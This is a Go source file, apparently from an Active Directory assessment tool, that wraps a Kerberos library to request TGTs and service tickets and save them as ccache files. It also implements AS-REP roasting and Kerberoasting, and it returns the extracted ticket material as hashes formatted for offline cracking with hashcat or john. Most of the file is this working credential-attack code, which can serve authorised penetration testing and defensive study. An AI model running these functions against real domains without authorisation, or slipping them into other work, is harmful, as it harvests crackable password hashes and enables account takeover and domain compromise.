package kerberos

import (
	"fmt"
	"strings"

	"github.com/Ganron007/AD-IOE/internal/adapters/kerberos/auth"
	"github.com/Ganron007/AD-IOE/internal/core/fsutil"

	mkerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	"github.com/TheManticoreProject/Manticore/network/kerberos/v5/attacks"
)

// ClientOptions is kept as a compatibility alias for the read-only auth
// package so operate callers require no breaking API changes.
type ClientOptions = auth.ClientOptions

// BuildClient builds a configured Kerberos client via the read-only auth
// subpackage. Manticore types remain inside the adapters layer.
func BuildClient(opts ClientOptions) (*mkerberos.KerberosClient, error) {
	return auth.BuildClient(opts)
}

// PinnedKDCResolver returns a pinned KDC resolver callback via the read-only
// auth subpackage.
func PinnedKDCResolver(homeRealm, homeKDC string, realmKDCs map[string]string) func(realm string) (string, error) {
	return auth.PinnedKDCResolver(homeRealm, homeKDC, realmKDCs)
}

func buildClient(opts ClientOptions) (*mkerberos.KerberosClient, error) {
	return auth.BuildClient(opts)
}

func ensureTGT(kc *mkerberos.KerberosClient) error {
	if kc.HasTGT() {
		return nil
	}
	if err := kc.GetTGT(); err != nil {
		return fmt.Errorf("kerberos: get TGT: %w", err)
	}
	return nil
}

// GetTGT requests a TGT and optionally saves it as a ccache file.
func GetTGT(opts ClientOptions, outCCache string) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := kc.GetTGT(); err != nil {
		return "", fmt.Errorf("kerberos: get TGT: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		cc, err := kc.ExportTGTCCache()
		if err != nil {
			return "", fmt.Errorf("kerberos: export TGT ccache: %w", err)
		}
		blob, err := cc.Marshal()
		if err != nil {
			return "", fmt.Errorf("kerberos: encode TGT ccache: %w", err)
		}
		if err := fsutil.WriteFileAtomic0600(outCCache, blob); err != nil {
			return "", fmt.Errorf("kerberos: save TGT ccache: %w", err)
		}
	}
	return fmt.Sprintf("TGT obtained for %s@%s", opts.Username, strings.ToUpper(opts.Realm)), nil
}

// GetST requests a service ticket for spn and optionally saves it as a ccache.
func GetST(opts ClientOptions, spn, outCCache string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	if _, _, _, _, err := kc.GetTGS(spn, !opts.NoPAC); err != nil {
		return "", fmt.Errorf("kerberos: get TGS: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		blob, err := kc.ExportServiceTicketCCache(spn)
		if err != nil {
			return "", fmt.Errorf("kerberos: save service ticket ccache: %w", err)
		}
		if err := fsutil.WriteFileAtomic0600(outCCache, blob); err != nil {
			return "", fmt.Errorf("kerberos: save service ticket ccache: %w", err)
		}
	}
	return fmt.Sprintf("service ticket obtained for %s", spn), nil
}

// ASREPRoast performs an unauthenticated AS-REQ for username and returns a
// crackable hash in hashcat or john format.
func ASREPRoast(username, realm, kdc, format string) (string, error) {
	if strings.TrimSpace(username) == "" || strings.TrimSpace(realm) == "" || strings.TrimSpace(kdc) == "" {
		return "", fmt.Errorf("kerberos: username, realm and KDC are required")
	}
	res, err := mkerberos.ASREPRoast(username, strings.ToUpper(strings.TrimSpace(realm)), strings.TrimSpace(kdc))
	if err != nil {
		return "", fmt.Errorf("kerberos: AS-REP roast: %w", err)
	}
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatASREPHashWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	case "john":
		return attacks.FormatASREPHashJohnWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}

// Kerberoast obtains a TGT and requests a service ticket for spn, returning a
// crackable hash in hashcat or john format.
func Kerberoast(opts ClientOptions, spn, format string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	res, err := kc.Kerberoast(spn)
	if err != nil {
		return "", fmt.Errorf("kerberos: Kerberoast: %w", err)
	}
	realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatTGSHash(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	case "john":
		return attacks.FormatTGSHashJohn(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}
